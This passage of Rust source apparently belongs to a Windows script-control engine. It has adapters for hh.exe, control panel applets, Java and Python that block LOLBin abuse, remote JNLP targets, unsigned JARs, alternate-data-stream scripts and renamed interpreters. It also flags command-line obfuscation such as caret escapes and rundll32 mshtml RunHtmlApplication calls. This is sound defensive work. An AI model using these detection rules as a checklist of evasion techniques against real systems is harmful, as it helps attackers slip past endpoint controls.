/// Compiled HTML Help (`hh.exe` / `.chm`) enforcement adapter (#98).
#[derive(Clone, Debug, Default)]
pub struct HhAdapter;

impl ScriptAdapter for HhAdapter {
    fn id(&self) -> &str {
        "hh"
    }

    fn default_script_type(&self) -> &str {
        ScriptTypeId::COMPILED_HTML
    }

    fn matches(&self, invocation: &ScriptInvocation) -> bool {
        matches_any_name(invocation, &["hh.exe"])
    }

    fn extract(
        &self,
        invocation: &ScriptInvocation,
        processor_match: Option<ProcessorMatch>,
    ) -> AdapterExtraction {
        build_extraction(
            self.id(),
            &ArgExtractorKind::Hh,
            self.default_script_type(),
            invocation,
            processor_match,
        )
    }

    fn evaluate_policy_guards(
        &self,
        invocation: &ScriptInvocation,
        extraction: &AdapterExtraction,
        settings: &ScriptSettings,
    ) -> Vec<AdapterGuardFinding> {
        let mut findings =
            common_guards(invocation, extraction, settings, self.default_script_type());
        let has_decompile = extraction
            .targets
            .iter()
            .any(|t| t.action_hint.as_deref() == Some("hh_decompile"))
            || extraction
                .normalized_cmdline
                .args
                .iter()
                .skip(1)
                .any(|a| normalize_dashes(a).eq_ignore_ascii_case("-decompile"));
        if has_decompile && !invocation.is_admin {
            findings.push(AdapterGuardFinding {
                guard_id: "hh.decompile_non_admin_blocked".to_owned(),
                reason: "hh.exe -decompile is blocked for non-administrators (LOLBin hardening)."
                    .to_owned(),
                script_type: ScriptTypeId::COMPILED_HTML.to_owned(),
                mandatory_block: true,
                severity: GuardSeverity::High,
            });
        }
        findings
    }
}

/// Control Panel Applet (`control.exe` / `rundll32 shell32.dll,Control_RunDLL`) adapter (#98).
#[derive(Clone, Debug, Default)]
pub struct ControlAdapter;

impl ScriptAdapter for ControlAdapter {
    fn id(&self) -> &str {
        "control"
    }

    fn default_script_type(&self) -> &str {
        ScriptTypeId::CONTROL_PANEL_APPLET
    }

    fn matches(&self, invocation: &ScriptInvocation) -> bool {
        if matches_any_name(invocation, &["control.exe"]) {
            return true;
        }
        if matches_any_name(invocation, &["rundll32.exe"]) {
            let lower = invocation.command_line.to_ascii_lowercase();
            return lower.contains("control_rundll") || lower.contains(".cpl");
        }
        false
    }

    fn extract(
        &self,
        invocation: &ScriptInvocation,
        processor_match: Option<ProcessorMatch>,
    ) -> AdapterExtraction {
        let kind = if matches_any_name(invocation, &["rundll32.exe"]) {
            ArgExtractorKind::Rundll32
        } else {
            ArgExtractorKind::Control
        };
        build_extraction(
            self.id(),
            &kind,
            self.default_script_type(),
            invocation,
            processor_match,
        )
    }

    fn evaluate_policy_guards(
        &self,
        invocation: &ScriptInvocation,
        extraction: &AdapterExtraction,
        settings: &ScriptSettings,
    ) -> Vec<AdapterGuardFinding> {
        common_guards(invocation, extraction, settings, self.default_script_type())
    }
}

/// Java (`java.exe` / `javaw.exe` / `javaws.exe`) enforcement adapter (#98).
#[derive(Clone, Debug, Default)]
pub struct JavaAdapter;

impl ScriptAdapter for JavaAdapter {
    fn id(&self) -> &str {
        "java"
    }

    fn default_script_type(&self) -> &str {
        ScriptTypeId::JAVA_ARCHIVE
    }

    fn matches(&self, invocation: &ScriptInvocation) -> bool {
        matches_any_name(invocation, &["java.exe", "javaw.exe", "javaws.exe"])
    }

    fn extract(
        &self,
        invocation: &ScriptInvocation,
        processor_match: Option<ProcessorMatch>,
    ) -> AdapterExtraction {
        let mut extraction = build_extraction(
            self.id(),
            &ArgExtractorKind::Java,
            self.default_script_type(),
            invocation,
            processor_match,
        );
        // Attach pure-Rust JAR signature verification when JAR bytes are supplied.
        for target in &mut extraction.targets {
            let is_jar = target
                .resolved_path
                .as_deref()
                .is_some_and(|p| p.to_ascii_lowercase().ends_with(".jar"))
                || target.raw.to_ascii_lowercase().ends_with(".jar");
            if is_jar
                && let Some(bytes) = target
                    .resolved_path
                    .as_deref()
                    .and_then(|p| invocation.lookup_target_bytes(p))
                    .or_else(|| invocation.lookup_target_bytes(&target.raw))
            {
                target.jar_report = Some(verify_jar(bytes, &JarOptions::default()));
            }
        }
        extraction
    }

    fn evaluate_policy_guards(
        &self,
        invocation: &ScriptInvocation,
        extraction: &AdapterExtraction,
        settings: &ScriptSettings,
    ) -> Vec<AdapterGuardFinding> {
        let mut findings =
            common_guards(invocation, extraction, settings, self.default_script_type());
        if settings.java.mode == JavaMode::Off {
            return Vec::new();
        }
        for target in &extraction.targets {
            if target.kind == TargetKind::Url {
                findings.push(AdapterGuardFinding {
                    guard_id: "java.remote_jnlp_blocked".to_owned(),
                    reason: format!(
                        "Remote Java JNLP/URL target `{}` is blocked (ISM-1486).",
                        safe_guard_target_label(target)
                    ),
                    script_type: ScriptTypeId::JAVA_ARCHIVE.to_owned(),
                    mandatory_block: true,
                    severity: GuardSeverity::High,
                });
            }
            if target.kind == TargetKind::ClasspathDir && settings.java.block_unpacked_classpath {
                findings.push(AdapterGuardFinding {
                    guard_id: "java.unpacked_classpath_blocked".to_owned(),
                    reason: format!(
                        "Java unpacked classpath directory `{}` is blocked by policy.",
                        target.raw
                    ),
                    script_type: ScriptTypeId::JAVA_ARCHIVE.to_owned(),
                    mandatory_block: false,
                    severity: GuardSeverity::Medium,
                });
            }
            let is_jar = is_jar_target(target);
            if settings.java.mode == JavaMode::SignedOnly && is_jar {
                match target.jar_report.as_ref() {
                    Some(jar) if jar.signing_state == JarSigningState::Valid => {}
                    Some(jar) => {
                        findings.push(AdapterGuardFinding {
                            guard_id: "java.unsigned_or_invalid_jar".to_owned(),
                            reason: format!(
                                "Java archive `{}` failed signed_only verification ({:?}).",
                                target.raw, jar.signing_state
                            ),
                            script_type: ScriptTypeId::JAVA_ARCHIVE.to_owned(),
                            mandatory_block: false,
                            severity: GuardSeverity::Medium,
                        });
                    }
                    None => {
                        findings.push(AdapterGuardFinding {
                            guard_id: "java.unsigned_or_invalid_jar".to_owned(),
                            reason: format!(
                                "Java archive `{}` could not be signature-verified in signed_only mode (missing JAR bytes).",
                                target.raw
                            ),
                            script_type: ScriptTypeId::JAVA_ARCHIVE.to_owned(),
                            mandatory_block: false,
                            severity: GuardSeverity::Medium,
                        });
                    }
                }
            }
        }
        findings
    }
}

/// Python (`python.exe` / `pythonw.exe` / `py.exe` / launcher stubs) adapter (#98).
#[derive(Clone, Debug, Default)]
pub struct PythonAdapter;

impl ScriptAdapter for PythonAdapter {
    fn id(&self) -> &str {
        "python"
    }

    fn default_script_type(&self) -> &str {
        ScriptTypeId::PYTHON
    }

    fn matches(&self, invocation: &ScriptInvocation) -> bool {
        if matches_any_name(
            invocation,
            &[
                "python.exe",
                "pythonw.exe",
                "python3.exe",
                "py.exe",
                "pyw.exe",
            ],
        ) {
            return true;
        }
        let lower = invocation.effective_file_name().to_ascii_lowercase();
        if lower.starts_with("python3.") && lower.ends_with(".exe") {
            return true;
        }
        // Distlib / pip launcher stub detection when image bytes are provided.
        invocation
            .image_bytes
            .as_deref()
            .is_some_and(|b| inspect_python_stub(b).is_python_stub)
    }

    fn extract(
        &self,
        invocation: &ScriptInvocation,
        processor_match: Option<ProcessorMatch>,
    ) -> AdapterExtraction {
        let mut extraction = build_extraction(
            self.id(),
            &ArgExtractorKind::Python,
            self.default_script_type(),
            invocation,
            processor_match,
        );
        if let Some(bytes) = invocation.image_bytes.as_deref() {
            let report = inspect_python_stub(bytes);
            if report.is_python_stub {
                let content_hash = report.script_sha256.as_ref().map(ToString::to_string);
                let normalised_hash = report.normalised_sha256.as_ref().map(ToString::to_string);
                extraction.targets.push(ScriptTarget {
                    raw: report
                        .entry_name
                        .clone()
                        .unwrap_or_else(|| "__main__.py".to_owned()),
                    path: Some(invocation.image_path.clone()),
                    resolved_path: Some(invocation.image_path.clone()),
                    kind: TargetKind::File,
                    script_type: ScriptTypeId::PYTHON.to_owned(),
                    is_remote: is_unc_path(&invocation.image_path),
                    is_ads: has_ads_stream(&invocation.image_path),
                    engine_override: None,
                    action_hint: Some("python_launcher_stub".to_owned()),
                    content_hash,
                    normalised_hash,
                    wsf_external_refs: Vec::new(),
                    jar_report: None,
                    python_stub_report: Some(report),
                });
            }
        }
        extraction.is_interactive = extraction.targets.is_empty();
        extraction
    }

    fn evaluate_policy_guards(
        &self,
        invocation: &ScriptInvocation,
        extraction: &AdapterExtraction,
        settings: &ScriptSettings,
    ) -> Vec<AdapterGuardFinding> {
        let mut findings =
            common_guards(invocation, extraction, settings, self.default_script_type());
        if settings.python.mode == PythonMode::Off {
            return Vec::new();
        }
        if settings.python.mode == PythonMode::FileOnly
            && extraction.is_interactive
            && !invocation.is_admin
        {
            findings.push(AdapterGuardFinding {
                guard_id: "python.interactive_repl_blocked".to_owned(),
                reason:
                    "Interactive Python REPL is blocked in file_only mode for non-administrators."
                        .to_owned(),
                script_type: ScriptTypeId::PYTHON.to_owned(),
                mandatory_block: false,
                severity: GuardSeverity::Medium,
            });
        }
        for target in &extraction.targets {
            if matches!(target.kind, TargetKind::InlineCode | TargetKind::Stdin)
                && matches!(
                    settings.python.mode,
                    PythonMode::Enforce | PythonMode::FileOnly
                )
                && !invocation.is_admin
            {
                findings.push(AdapterGuardFinding {
                    guard_id: "python.inline_code_blocked".to_owned(),
                    reason: format!(
                        "Python inline/stdin execution ({:?}) is blocked for non-administrators.",
                        target.kind
                    ),
                    script_type: ScriptTypeId::PYTHON.to_owned(),
                    mandatory_block: false,
                    severity: GuardSeverity::High,
                });
            }
            if target.kind == TargetKind::Module {
                let allowed = settings
                    .python
                    .allowed_modules
                    .iter()
                    .any(|m| m.eq_ignore_ascii_case(&target.raw));
                if !allowed && !invocation.is_admin {
                    findings.push(AdapterGuardFinding {
                        guard_id: "python.module_not_allowlisted".to_owned(),
                        reason: format!(
                            "Python module `-m {}` is not in `scripts.python.allowed_modules`.",
                            target.raw
                        ),
                        script_type: ScriptTypeId::PYTHON.to_owned(),
                        mandatory_block: false,
                        severity: GuardSeverity::Medium,
                    });
                }
            }
        }
        findings
    }
}

/// Generic configured-processor adapter wrapping any [`Processor`] from
/// [`ScriptRegistry`] (covers PowerShell, Perl, Ruby, Tcl, Node, MMC,
/// POSIX shells, and admin-defined [`ArgExtractorKind::Generic`] interpreters, #92, #98).
#[derive(Clone, Debug)]
pub struct GenericProcessorAdapter {
    processor: Processor,
    script_type: String,
}

impl GenericProcessorAdapter {
    /// Creates an adapter backed by `processor` and its primary `script_type`.
    #[must_use]
    pub fn new(processor: Processor, script_type: impl Into<String>) -> Self {
        Self {
            processor,
            script_type: script_type.into(),
        }
    }

    /// Underlying processor definition.
    #[must_use]
    pub const fn processor(&self) -> &Processor {
        &self.processor
    }
}

impl ScriptAdapter for GenericProcessorAdapter {
    fn id(&self) -> &str {
        &self.processor.id
    }

    fn default_script_type(&self) -> &str {
        &self.script_type
    }

    fn matches(&self, invocation: &ScriptInvocation) -> bool {
        let candidate = invocation.as_processor_candidate();
        if self.processor.match_candidate(&candidate).is_some() {
            return true;
        }
        let name = invocation.effective_file_name();
        self.processor
            .image_names
            .iter()
            .any(|n| n.eq_ignore_ascii_case(name))
    }

    fn extract(
        &self,
        invocation: &ScriptInvocation,
        processor_match: Option<ProcessorMatch>,
    ) -> AdapterExtraction {
        let mut extraction = build_extraction(
            &self.processor.id,
            &self.processor.arg_extractor,
            &self.script_type,
            invocation,
            processor_match,
        );
        extraction.is_interactive = extraction.targets.is_empty();
        extraction
    }

    fn evaluate_policy_guards(
        &self,
        invocation: &ScriptInvocation,
        extraction: &AdapterExtraction,
        settings: &ScriptSettings,
    ) -> Vec<AdapterGuardFinding> {
        common_guards(invocation, extraction, settings, &self.script_type)
    }
}

/// Dispatches process invocations to the matching typed or generic [`ScriptAdapter`].
#[derive(Debug)]
pub struct ScriptAdapterRegistry {
    registry: ScriptRegistry,
    typed_adapters: Vec<Box<dyn ScriptAdapter>>,
}

impl ScriptAdapterRegistry {
    /// Builds the default registry using the built-in 24-type [`ScriptRegistry`].
    #[must_use]
    pub fn builtin() -> Self {
        Self::from_registry(ScriptRegistry::builtin())
    }

    /// Builds an adapter registry backed by a policy-configured [`ScriptRegistry`].
    #[must_use]
    pub fn from_registry(registry: ScriptRegistry) -> Self {
        let typed_adapters: Vec<Box<dyn ScriptAdapter>> = vec![
            Box::new(WshAdapter),
            Box::new(MshtaAdapter),
            Box::new(CmdAdapter),
            Box::new(RegistryAdapter),
            Box::new(MsiWusaAdapter),
            Box::new(HhAdapter),
            Box::new(ControlAdapter),
            Box::new(JavaAdapter),
            Box::new(PythonAdapter),
        ];
        Self {
            registry,
            typed_adapters,
        }
    }

    /// Underlying [`ScriptRegistry`].
    #[must_use]
    pub const fn script_registry(&self) -> &ScriptRegistry {
        &self.registry
    }

    /// Resolves the matching adapter and optional multi-attribute [`ProcessorMatch`]
    /// for `invocation`.
    #[must_use]
    pub fn resolve(
        &self,
        invocation: &ScriptInvocation,
    ) -> Option<(Box<dyn ScriptAdapter>, Option<ProcessorMatch>)> {
        let candidate = invocation.as_processor_candidate();
        let proc_match = identify_processor(&self.registry.processors, &candidate);

        // 1. If multi-attribute identification matched a processor handled by a typed adapter,
        //    dispatch to that typed adapter even if the binary was renamed on disk!
        if let Some(ref pm) = proc_match
            && let Some(typed) = typed_adapter_for_processor_id(&pm.processor_id, invocation)
        {
            return Some((typed, Some(pm.clone())));
        }

        // 2. Direct match against typed adapters by name / command line / launcher stub.
        for adapter in &self.typed_adapters {
            if adapter.matches(invocation) {
                return Some((clone_typed_adapter(adapter.id()), proc_match));
            }
        }

        // 3. Multi-attribute match against any remaining built-in or custom processor.
        if let Some(pm) = proc_match
            && let Some(proc_def) = self
                .registry
                .processors
                .iter()
                .find(|p| p.id == pm.processor_id)
        {
            let stype = self.primary_script_type_for_processor(&proc_def.id);
            return Some((
                Box::new(GenericProcessorAdapter::new(proc_def.clone(), stype)),
                Some(pm),
            ));
        }

        // 4. Fallback name match against configured registry processors (for example
        //    custom admin-defined interpreters when PE metadata was not supplied).
        let name = invocation.effective_file_name();
        if let Some(proc_def) = self
            .registry
            .processors
            .iter()
            .find(|p| p.image_names.iter().any(|n| n.eq_ignore_ascii_case(name)))
        {
            let stype = self.primary_script_type_for_processor(&proc_def.id);
            return Some((
                Box::new(GenericProcessorAdapter::new(proc_def.clone(), stype)),
                None,
            ));
        }

        None
    }

    fn primary_script_type_for_processor(&self, processor_id: &str) -> String {
        self.registry
            .types
            .iter()
            .find(|t| t.processors.iter().any(|p| p == processor_id))
            .map_or_else(
                || ScriptTypeId::POWERSHELL.to_owned(),
                |t| t.id.as_str().to_owned(),
            )
    }
}

fn typed_adapter_for_processor_id(
    processor_id: &str,
    invocation: &ScriptInvocation,
) -> Option<Box<dyn ScriptAdapter>> {
    match processor_id {
        "wscript" | "cscript" => Some(Box::new(WshAdapter)),
        "mshta" => Some(Box::new(MshtaAdapter)),
        "cmd" => Some(Box::new(CmdAdapter)),
        "reg" | "regedit" | "regini" => Some(Box::new(RegistryAdapter)),
        "msiexec" | "wusa" => Some(Box::new(MsiWusaAdapter)),
        "hh" => Some(Box::new(HhAdapter)),
        "control" => Some(Box::new(ControlAdapter)),
        "java" | "javaw" | "javaws" => Some(Box::new(JavaAdapter)),
        "python" | "pythonw" | "py" => Some(Box::new(PythonAdapter)),
        "rundll32" => {
            if MshtaAdapter.matches(invocation) {
                Some(Box::new(MshtaAdapter))
            } else if ControlAdapter.matches(invocation) {
                Some(Box::new(ControlAdapter))
            } else {
                None
            }
        }
        _ => None,
    }
}

fn clone_typed_adapter(id: &str) -> Box<dyn ScriptAdapter> {
    match id {
        "wsh" => Box::new(WshAdapter),
        "mshta" => Box::new(MshtaAdapter),
        "cmd" => Box::new(CmdAdapter),
        "registry" => Box::new(RegistryAdapter),
        "msi_wusa" => Box::new(MsiWusaAdapter),
        "hh" => Box::new(HhAdapter),
        "control" => Box::new(ControlAdapter),
        "java" => Box::new(JavaAdapter),
        _ => Box::new(PythonAdapter),
    }
}

fn matches_any_name(invocation: &ScriptInvocation, names: &[&str]) -> bool {
    let disk = invocation.effective_file_name();
    if names.iter().any(|n| n.eq_ignore_ascii_case(disk)) {
        return true;
    }
    invocation
        .original_filename
        .as_deref()
        .is_some_and(|orig| names.iter().any(|n| n.eq_ignore_ascii_case(orig)))
}

fn build_extraction(
    adapter_id: &str,
    extractor_kind: &ArgExtractorKind,
    default_script_type: &str,
    invocation: &ScriptInvocation,
    processor_match: Option<ProcessorMatch>,
) -> AdapterExtraction {
    let image_hint = invocation
        .original_filename
        .as_deref()
        .or(Some(invocation.effective_file_name()));
    let normalized_cmdline = normalize_cmdline(&invocation.command_line, image_hint);

    let mut obfuscation_flags = BTreeSet::new();
    if has_unicode_dashes(&invocation.command_line) {
        obfuscation_flags.insert(ObfuscationFlag::UnicodeDashes);
    }
    if !normalized_cmdline.decoded_payloads.is_empty() {
        obfuscation_flags.insert(ObfuscationFlag::PowerShellEncodedCommand);
    }
    if let Some(ref pm) = processor_match {
        if pm.is_renamed {
            obfuscation_flags.insert(ObfuscationFlag::RenamedInterpreter);
        }
        if pm.is_relocated {
            obfuscation_flags.insert(ObfuscationFlag::RelocatedInterpreter);
        }
    }

    let extracted = extract_for_kind(extractor_kind, &invocation.command_line);
    let mut targets = Vec::with_capacity(extracted.len());
    for raw_target in extracted {
        let target = enrich_target(raw_target, default_script_type, invocation);
        if target.is_ads {
            obfuscation_flags.insert(ObfuscationFlag::AlternateDataStream);
        }
        if target.kind == TargetKind::Url {
            obfuscation_flags.insert(ObfuscationFlag::RemoteUrlTarget);
        }
        if target.engine_override.is_some() {
            obfuscation_flags.insert(ObfuscationFlag::EngineOverride);
        }
        targets.push(target);
    }

    AdapterExtraction {
        adapter_id: adapter_id.to_owned(),
        processor_match,
        normalized_cmdline,
        targets,
        obfuscation_flags,
        is_interactive: false,
    }
}

fn enrich_target(
    t: ExtractedTarget,
    default_script_type: &str,
    invocation: &ScriptInvocation,
) -> ScriptTarget {
    let path = t.normalized_path.clone();
    let resolved_path = path.as_deref().map(|p| {
        let stripped = strip_extended_prefix(p);
        resolve_relative_path(stripped, invocation.cwd.as_deref())
    });
    let (content_hash, normalised_hash) = resolved_path
        .as_deref()
        .and_then(|p| invocation.lookup_target_bytes(p))
        .or_else(|| {
            path.as_deref()
                .and_then(|p| invocation.lookup_target_bytes(p))
        })
        .or_else(|| invocation.lookup_target_bytes(&t.raw))
        .map_or((None, None), hash_script_bytes);

    let script_type = t
        .script_type_hint
        .unwrap_or_else(|| default_script_type.to_owned());

    ScriptTarget {
        raw: t.raw,
        path,
        resolved_path,
        kind: t.kind,
        script_type,
        is_remote: t.is_remote,
        is_ads: t.is_ads,
        engine_override: t.engine_override,
        action_hint: t.action_hint,
        content_hash,
        normalised_hash,
        wsf_external_refs: Vec::new(),
        jar_report: None,
        python_stub_report: None,
    }
}

fn common_guards(
    invocation: &ScriptInvocation,
    extraction: &AdapterExtraction,
    settings: &ScriptSettings,
    default_script_type: &str,
) -> Vec<AdapterGuardFinding> {
    let mut findings = Vec::new();
    if let Some(ref pm) = extraction.processor_match {
        if pm.is_renamed && settings.block_renamed_interpreters {
            findings.push(AdapterGuardFinding {
                guard_id: "interpreter.renamed_blocked".to_owned(),
                reason: format!(
                    "Renamed script processor `{}` (identified as `{}`) is blocked by policy.",
                    invocation.effective_file_name(),
                    pm.processor_id
                ),
                script_type: default_script_type.to_owned(),
                mandatory_block: false,
                severity: GuardSeverity::High,
            });
        }
        if pm.is_relocated && settings.block_relocated_interpreters && !invocation.is_admin {
            findings.push(AdapterGuardFinding {
                guard_id: "interpreter.relocated_blocked".to_owned(),
                reason: format!(
                    "Relocated script processor `{}` at `{}` is outside default install locations.",
                    pm.processor_id, invocation.image_path
                ),
                script_type: default_script_type.to_owned(),
                mandatory_block: false,
                severity: GuardSeverity::High,
            });
        }
    }
    for target in &extraction.targets {
        if target.is_ads {
            findings.push(AdapterGuardFinding {
                guard_id: "script.ads_target_blocked".to_owned(),
                reason: format!(
                    "Script hosted inside NTFS alternate data stream `{}` is blocked by default.",
                    target.raw
                ),
                script_type: target.script_type.clone(),
                mandatory_block: false,
                severity: GuardSeverity::High,
            });
        }
        if target.is_remote && settings.block_scripts_on_network_paths {
            findings.push(AdapterGuardFinding {
                guard_id: "script.network_path_blocked".to_owned(),
                reason: format!(
                    "Script target `{}` on a remote/network path is blocked by policy.",
                    target.raw
                ),
                script_type: target.script_type.clone(),
                mandatory_block: false,
                severity: GuardSeverity::High,
            });
        }
    }
    findings
}

fn hash_script_bytes(bytes: &[u8]) -> (Option<String>, Option<String>) {
    if bytes.is_empty() {
        return (None, None);
    }
    let raw_hex = sha256_hex(bytes);
    let stripped = bytes.strip_prefix(&[0xEF, 0xBB, 0xBF]).unwrap_or(bytes);
    let mut normalised = Vec::with_capacity(stripped.len());
    let mut i = 0;
    while i < stripped.len() {
        if stripped[i] == b'\r' {
            normalised.push(b'\n');
            if stripped.get(i + 1) == Some(&b'\n') {
                i += 2;
            } else {
                i += 1;
            }
        } else {
            normalised.push(stripped[i]);
            i += 1;
        }
    }
    let norm_hex = sha256_hex(&normalised);
    (Some(raw_hex), Some(norm_hex))
}

fn sha256_hex(bytes: &[u8]) -> String {
    let digest = Sha256::digest(bytes);
    let mut out = String::with_capacity(64);
    for b in digest {
        use std::fmt::Write as _;
        let _ = write!(&mut out, "{b:02x}");
    }
    out
}

fn strip_extended_prefix(path: &str) -> &str {
    path.strip_prefix(r"\\?\UNC\")
        .or_else(|| path.strip_prefix(r"\\?\"))
        .unwrap_or(path)
}

fn resolve_relative_path(path: &str, cwd: Option<&str>) -> String {
    let is_abs = path.starts_with(r"\\")
        || path.starts_with('/')
        || (path.len() >= 2 && path.as_bytes()[1] == b':');
    if is_abs {
        return path.to_owned();
    }
    match cwd {
        Some(dir) if !dir.is_empty() => {
            let trimmed = dir.trim_end_matches(['\\', '/']);
            let sep = if dir.contains('\\') { '\\' } else { '/' };
            format!("{trimmed}{sep}{path}")
        }
        _ => path.to_owned(),
    }
}

fn parent_dir(path: &str) -> Option<&str> {
    path.rfind(['\\', '/']).map(|idx| &path[..idx])
}

fn is_remote_url(s: &str) -> bool {
    let lower = s.to_ascii_lowercase();
    lower.starts_with("http://") || lower.starts_with("https://") || lower.starts_with("ftp://")
}

fn is_unc_path(s: &str) -> bool {
    s.starts_with(r"\\") && !s.starts_with(r"\\?\") && !s.starts_with(r"\\.\")
}

fn has_ads_stream(path: &str) -> bool {
    let cleaned = strip_extended_prefix(path);
    let after_drive = if cleaned.len() >= 2 && cleaned.as_bytes()[1] == b':' {
        &cleaned[2..]
    } else {
        cleaned
    };
    after_drive.contains(':')
}

fn has_unicode_dashes(s: &str) -> bool {
    s.chars().any(|c| {
        matches!(
            c,
            '\u{2012}' | '\u{2013}' | '\u{2014}' | '\u{2015}' | '\u{2212}'
        )
    })
}

fn detect_cmd_obfuscation(raw: &str, flags: &mut BTreeSet<ObfuscationFlag>) {
    let stripped = strip_cmd_obfuscation(raw);
    if stripped != raw {
        if raw.contains('^') {
            flags.insert(ObfuscationFlag::CaretEscapes);
        }
        if raw.contains("\"\"") {
            flags.insert(ObfuscationFlag::EmptyQuoteSplitting);
        }
    }
}

fn has_cmd_chaining(raw: &str) -> bool {
    let stripped = strip_cmd_obfuscation(raw);
    let mut in_quotes = false;
    for c in stripped.chars() {
        match c {
            '"' => in_quotes = !in_quotes,
            '&' | '|' | '>' if !in_quotes => return true,
            _ => {}
        }
    }
    false
}

fn is_jar_target(target: &ScriptTarget) -> bool {
    target.kind == TargetKind::File
        && (target
            .resolved_path
            .as_deref()
            .is_some_and(|p| p.to_ascii_lowercase().ends_with(".jar"))
            || target.raw.to_ascii_lowercase().ends_with(".jar"))
}

fn rundll32_invokes_html_application(command_line: &str) -> bool {
    let args = split_args(command_line);
    // `rundll32.exe <dll>,<export>` (or `<dll> <export>`): inspect the DLL/export position only.
    let Some(first) = args.get(1) else {
        return false;
    };
    let lower_first = first.trim_matches('"').to_ascii_lowercase();
    let check_dll = |dll: &str| {
        let base = dll.rsplit(['\\', '/']).next().unwrap_or(dll);
        base == "mshtml" || base == "mshtml.dll"
    };
    if let Some((dll, export)) = lower_first.split_once(',') {
        let exp = export.trim().trim_start_matches('#');
        return check_dll(dll.trim())
            && (exp == "runhtmlapplication" || exp.starts_with("runhtmlapplication "));
    }
    if check_dll(&lower_first)
        && let Some(second) = args.get(2)
    {
        let exp = second
            .trim_matches('"')
            .trim_start_matches(',')
            .trim()
            .to_ascii_lowercase();
        return exp == "runhtmlapplication";
    }
    false
}

fn safe_guard_target_label(target: &ScriptTarget) -> String {
    match target.kind {
        TargetKind::InlineCode => {
            format!(
                "[inline_code:sha256:{}]",
                &sha256_hex(target.raw.as_bytes())[..8]
            )
        }
        TargetKind::ProtocolScript => format!(
            "[protocol_script:sha256:{}]",
            &sha256_hex(target.raw.as_bytes())[..8]
        ),
        TargetKind::Url => {
            let trimmed = target.raw.trim().trim_matches('"');
            if let Some(scheme_pos) = trimmed.find("://") {
                let scheme_prefix = &trimmed[..scheme_pos + 3];
                let rest = &trimmed[scheme_pos + 3..];
                let no_qf = &rest[..rest.find(['?', '#']).unwrap_or(rest.len())];
                let (authority, path) = match no_qf.find(['/', '\\']) {
                    Some(idx) => (&no_qf[..idx], &no_qf[idx..]),
                    None => (no_qf, ""),
                };
                let clean_authority = match authority.rfind('@') {
                    Some(at) => &authority[at + 1..],
                    None => authority,
                };
                truncate_bytes(&format!("{scheme_prefix}{clean_authority}{path}"), 128).to_owned()
            } else {
                let end = trimmed.find(['?', '#']).unwrap_or(trimmed.len());
                truncate_bytes(&trimmed[..end], 128).to_owned()
            }
        }
        _ => truncate_bytes(&target.raw, 128).to_owned(),
    }
}

fn rundll32_space_separated_html_payload(command_line: &str) -> Option<String> {
    let args = split_args(command_line);
    let first = args.get(1)?.trim_matches('"').to_ascii_lowercase();
    if first.contains(',') {
        return None;
    }
    let base = first.rsplit(['\\', '/']).next().unwrap_or(&first);
    if base != "mshtml" && base != "mshtml.dll" {
        return None;
    }
    let second = args
        .get(2)?
        .trim_matches('"')
        .trim_start_matches(',')
        .trim()
        .to_ascii_lowercase();
    if second != "runhtmlapplication" {
        return None;
    }
    if args.len() <= 3 {
        return None;
    }
    Some(args[3..].join(" "))
}

fn has_cmd_non_interactive_exec_flag(args: &[String]) -> bool {
    for arg in args.iter().skip(1) {
        let lower = arg.to_ascii_lowercase();
        if lower == "/c" || lower == "-c" {
            return true;
        }
        if lower == "/k" || lower == "-k" {
            // Everything after `/k` is command text for an interactive shell.
            return false;
        }
        if !(lower.starts_with('/') || lower.starts_with('-')) {
            return false;
        }
    }
    false
}

fn has_silent_installer_flag(args: &[String]) -> bool {
    args.iter().skip(1).any(|a| {
        let lower = a.to_ascii_lowercase();
        matches!(
            lower.as_str(),
            "/q" | "/qn" | "/qb" | "/qr" | "/quiet" | "-q" | "-qn" | "--quiet"
        ) || lower.starts_with("/qn")
    })
}

fn wsh_engine_matches_extension(engine: &str, path: &str) -> bool {
    let ext = path.rsplit('.').next().unwrap_or("").to_ascii_lowercase();
    let eng = engine.to_ascii_lowercase();
    match eng.as_str() {
        "vbscript" | "vbs" => matches!(ext.as_str(), "vbs" | "vbe"),
        "jscript" | "js" => matches!(ext.as_str(), "js" | "jse"),
        _ => false,
    }
}

fn infer_wsh_type(path: &str) -> &'static str {
    let lower = path.to_ascii_lowercase();
    if lower.ends_with(".js") || lower.ends_with(".jse") {
        ScriptTypeId::JSCRIPT
    } else if lower.ends_with(".wsf") || lower.ends_with(".wsh") {
        ScriptTypeId::WSF
    } else if lower.ends_with(".wsc") || lower.ends_with(".sct") {
        ScriptTypeId::WINDOWS_SCRIPT_COMPONENT
    } else {
        ScriptTypeId::VBSCRIPT
    }
}

/// Extracts `<script ... src="...">` external references from WSF XML content,
/// skipping XML comments (`<!-- ... -->`), resolving each include relative to
/// the declaring file's directory, and recursively following local `.wsf`
/// includes up to [`MAX_WSF_INCLUDE_DEPTH`].
fn collect_wsf_script_refs(
    bytes: &[u8],
    base_dir: Option<&str>,
    invocation: &ScriptInvocation,
    visited: &mut BTreeSet<String>,
    depth: usize,
) -> Vec<(String, Option<String>)> {
    if depth >= MAX_WSF_INCLUDE_DEPTH {
        return Vec::new();
    }
    let Ok(text) = std::str::from_utf8(bytes) else {
        return Vec::new();
    };
    let mut out = Vec::new();
    let lower = text.to_ascii_lowercase();
    let bytes_l = lower.as_bytes();
    let mut cursor = 0usize;
    while cursor < bytes_l.len() {
        let Some(rel_lt) = lower[cursor..].find('<') else {
            break;
        };
        let pos = cursor + rel_lt;
        if lower[pos..].starts_with("<![cdata[") {
            // Skip entire CDATA section as literal text so `<!--` inside inline script
            // strings is never mistaken for an unclosed XML comment that hides later includes.
            if let Some(end_cd) = lower[pos + 9..].find("]]>") {
                cursor = pos + 9 + end_cd + 3;
                continue;
            }
            break;
        }
        if lower[pos..].starts_with("<!--") {
            // Skip entire XML comment so commented-out `<script src="...">` never triggers guards.
            if let Some(end_c) = lower[pos + 4..].find("-->") {
                cursor = pos + 4 + end_c + 3;
                continue;
            }
            break;
        }
        if lower[pos..].starts_with("<script") {
            let after_name = pos + "<script".len();
            let valid_tag = bytes_l
                .get(after_name)
                .is_some_and(|b| b.is_ascii_whitespace() || matches!(b, b'>' | b'/'));
            if valid_tag {
                let Some(end_rel) = find_xml_tag_end(&text[pos..]) else {
                    break;
                };
                let tag = &text[pos..pos + end_rel + 1];
                if let Some(src) = extract_xml_attr(tag, "src")
                    && !src.is_empty()
                {
                    let resolved = if is_remote_url(&src) {
                        None
                    } else {
                        Some(resolve_relative_path(strip_extended_prefix(&src), base_dir))
                    };
                    out.push((src.clone(), resolved.clone()));
                    if src.to_ascii_lowercase().ends_with(".wsf") {
                        let lookup_key = resolved.as_deref().unwrap_or(&src);
